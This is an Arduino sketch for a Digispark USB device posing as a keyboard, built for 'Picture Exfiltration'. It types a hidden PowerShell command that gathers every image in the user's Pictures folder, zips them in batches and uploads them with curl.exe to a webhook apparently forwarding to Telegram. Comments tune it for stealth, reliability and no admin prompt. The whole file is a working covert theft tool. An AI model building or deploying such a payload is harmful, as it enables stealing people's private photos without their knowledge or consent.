#include "DigiKeyboard.h"
#include <avr/pgmspace.h>

/* Paste your webhook URL here (keep the double quotes) */
#define WEBHOOK_URL "https://YOUR-APP.onrender.com/PASTE-YOUR-TOKEN"

/*
 * Roughly how much raw image data goes into one archive. Telegram's Bot API
 * refuses sendDocument bodies over 50 MB, so this stays comfortably below it.
 * Lower it if uploads time out on a slow link; every archive is its own message.
 */
#define CHUNK "45MB"

/*
 * The work budget: how long the light stays solid ON after Enter, at the end of
 * which the light drops to the "safe to unplug" pattern.
 *
 * This number is a budget counted from the moment Enter is pressed -- it covers
 * PowerShell starting, enumeration, packing and uploading. Typing happens
 * BEFORE this wait, so it is already paid for by the time the clock starts.
 *
 * How the run breaks down, measured on the test machine:
 *
 *     ~0.4 s   start-up blinks
 *      3.0 s   settle, let the desktop see the keyboard
 *     ~2.5 s   open cmd, let it paint
 *     13.8 s   type the command (691 chars x 20 ms, see below)
 *     ~12.7 s  start PowerShell, enumerate, pack and upload 2 batches
 *     ------
 *     ~32 s    total on a warm endpoint with local files
 *
 * The 13.8 s is why this constant exists at all: each character is a press and
 * a release, and the USB stack accepts one HID report per
 * USB_CFG_INTR_POLL_INTERVAL (10 ms), so typing is the slowest stage and a
 * "wait a moment after Enter" delay was expiring before the upload began.
 *
 * 45 s from Enter is the 12.7 s measured need plus a wide margin for a slow
 * uplink, slow hydration of OneDrive placeholders, or Render spinning up from
 * sleep (~30-60 s on the first request after idling).
 */
#define BUSY_MS 45000

/*
 * How many times a batch is re-packed before it is given up on. See WHY THE
 * PACK IS RETRIED.
 */
#define RETRIES "3"

#define LED_PIN 1

/*
 * Light-off blink: N pulses of ON_MS lit / OFF_MS dark, then a short pause
 * before repeating. Slow enough to read as "finished, unplug me" rather than
 * looking like a fault.
 */
#define IDLE_ON_MS 120
#define IDLE_OFF_MS 880

/*
 * Picture Exfiltration
 * Flow:
 *   1. Win+R -> cmd -> a single hidden PowerShell command
 *   2. It lists every image in the user's Pictures folder, newest first
 *   3. Packs them into 45 MB batches, zipped in %TEMP%
 *   4. Uploads each batch as multipart/form-data to a webhook
 *   5. Deletes the archive
 *
 * WHY SEND INSTEAD OF COPY
 *   There is nowhere on the ATtiny85 to put the pictures: 8 KB of flash, no
 *   mass storage. Typing the file bytes out through the keyboard would take
 *   hours. So the target machine does the packing and the upload, and the
 *   device only contributes roughly 680 keystrokes.
 *
 * WHY Pictures IS FOUND AT RUNTIME
 *   The obvious C:\Users\<user>\Pictures is wrong on a machine where OneDrive
 *   has redirected the shell folder -- on the test machine GetFolderPath
 *   returns C:\Users\<user>\OneDrive\Pictures. [Environment]::GetFolderPath
 *   reads the redirected path out of the registry, so nothing has to be guessed
 *   from the profile layout. The $env:USERPROFILE fallback covers the shell
 *   folder being empty, which happens on some stripped images.
 *
 * WHY THE FILES ARE BATCHED
 *   A large library will not fit in one Telegram document. Files are collected
 *   until the next one would push the batch past CHUNK, then the batch is
 *   zipped and sent. The size test happens BEFORE a file is added, so a batch
 *   cannot overshoot by one large file. Newest first, so the most recent
 *   pictures arrive first and a run cut short still delivers something useful.
 *
 * WHY curl.exe AND NOT Invoke-RestMethod
 *   -Form only exists from PowerShell 6 onward. Windows 10/11 ships Windows
 *   PowerShell 5.1, where the multipart upload would have to be assembled by
 *   hand. curl.exe has shipped in System32 since Windows 10 1803, needs no
 *   setup, and does multipart in one flag.
 *
 * WHY file=@$z IS UNQUOTED
 *   The whole body is already inside the double quotes of `powershell -c "..."`,
 *   so a quoted -F value would need escaped inner double quotes and survive
 *   both cmd and PowerShell parsing. Left bare, PowerShell expands $z itself
 *   and the argument arrives as file=@C:\...\NAME-1.zip. Single quotes are then
 *   only needed around the URL, where they keep the token's case intact.
 *
 * WHY THE PACK IS RETRIED
 *   On a machine with OneDrive Files On-Demand the pictures are not real bytes
 *   on disk: they are reparse-point placeholders that hydrate from the cloud
 *   when something reads them. Compress-Archive reads the source through a
 *   buffered MemoryStream and gives up with "The cloud operation was not
 *   completed before the time-out period expired" when a placeholder is slow
 *   to hydrate -- and it reports that the same way as a hard failure, writing
 *   no output at all.
 *   Each retry re-reads the file via `ls $g` instead of reusing the listed
 *   names, so a file that vanished between listing and packing is skipped
 *   instead of failing the batch forever. Three attempts is enough for a
 *   timeout, and a batch that still fails is dropped while the rest continue.
 *
 *   Deleting the zip is guarded by `if(test-path $z)`, because the first
 *   failing attempt leaves no file behind and an unguarded `rm` then prints a
 *   not-found error over the top of the real one.
 *
 * WHY -m 600
 *   A big archive on a slow uplink takes minutes. curl gives up after ten of
 *   them rather than hanging on a dead webhook forever; the `;` before the
 *   cleanup means the temporary zip is deleted either way.
 *
 * NOTE: no admin rights and no UAC prompt. Everything here works from a normal
 *   user session, which removes a whole class of timing failures.
 *
 * NOTE: the LED timeline tracks the TYPING, not the upload. Once the command
 *   has been entered, Windows runs it whether or not the device is still
 *   plugged in; a large library can still be uploading after the LED goes out.
 *
 * Flash with the Arduino IDE + Digistump AVR boards package (16.5 MHz).
 */

const char SCRIPT[] PROGMEM =
  "$p=[Environment]::GetFolderPath('MyPictures');"
  "if(!$p){$p=$env:USERPROFILE+'\\Pictures'};"
  "$c=@();$b=@();$t=0;"
  "foreach($x in (ls $p -Recurse -File -Include "
  "*.jpg,*.jpeg,*.png,*.bmp,*.gif,*.webp,*.heic -EA 0"
  "|sort LastWriteTime -Desc)){"
  "if($t -and $t+$x.Length -gt " CHUNK "){$c+=,$b;$b=@();$t=0};"
  "$b+=$x.FullName;$t+=$x.Length};"
  "$c+=,$b;$i=0;"
  "foreach($g in $c){if($g){"
  "$i++;$z=$env:TEMP+'\\'+$env:COMPUTERNAME+'-'+$i+'.zip';"
  "for($n=0;$n -lt " RETRIES " -and !(test-path $z);$n++){try{"
  "Compress-Archive (ls $g -File -EA 0|% FullName) $z -Force"
  "}catch{rm $z -Force -EA 0}};"
  "if(test-path $z){"
  "curl.exe -s -m 600 -o NUL -F file=@$z '" WEBHOOK_URL "';"
  "rm $z -Force}"
  "}}";

void typeProgmem(const char *s) {
  char b[2] = {0};
  while ((b[0] = pgm_read_byte(s++))) DigiKeyboard.print(b);
}

/* Set once the busy budget has elapsed; loop() then pulses the light forever. */
bool done = false;

void blinkDone() {
  for (uint8_t i = 0; i < 3; i++) {
    digitalWrite(LED_PIN, HIGH);
    DigiKeyboard.delay(IDLE_ON_MS);
    digitalWrite(LED_PIN, LOW);
    DigiKeyboard.delay(IDLE_OFF_MS);
  }
  DigiKeyboard.delay(1200);          /* longer gap, so the groups are countable */
}

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  /*
   * Two quick blinks on plug-in: "the device is alive and about to type".
   * Fast and double -- the finish signal is three slow pulses, so the two are
   * never confused. DigiKeyboard.delay(), not delay(), so the USB stack keeps
   * polling and the host enumerates the keyboard while we wait.
   */
  for (uint8_t i = 0; i < 2; i++) {
    digitalWrite(LED_PIN, HIGH);
    DigiKeyboard.delay(80);
    digitalWrite(LED_PIN, LOW);
    DigiKeyboard.delay(120);
  }

  /* Let the target finish booting and recognise the USB keyboard */
  DigiKeyboard.delay(3000);
  DigiKeyboard.sendKeyStroke(0);

  digitalWrite(LED_PIN, HIGH);

  /* ---- Open a console ---- */
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);          /* GUI R */
  DigiKeyboard.delay(700);
  DigiKeyboard.print("cmd");
  DigiKeyboard.delay(300);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1500);                                 /* let cmd paint */

  /* ---- Hand over the work ---- */
  DigiKeyboard.print("powershell -nop -w h -c \"");
  typeProgmem(SCRIPT);
  DigiKeyboard.print("\"&exit");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);

  /*
   * ---- Busy: light steady ON ----
   * Holding the light on for the whole budget is the point: while any typing,
   * packing or uploading can still be happening, the light must not invite an
   * unplug. It stays on from the first keystroke until BUSY_MS is up.
   */
  DigiKeyboard.delay(BUSY_MS);

  /*
   * ---- Done: slow blinks, repeating ----
   * The light never signals completion on its own -- nothing is sent back over
   * HID -- so this is a time budget expiring, not a confirmed upload. Three
   * slow pulses read as "finished", distinguishably slower and steadier than
   * the two quick start-up blinks.
   *
   * The pattern repeats in loop() rather than blinking once, because a single
   * burst is easy to miss if you look away. A light still pulsing means the
   * run is over and the device can be pulled.
   */
  blinkDone();
  done = true;
}

void loop() {
  if (done) blinkDone();
}
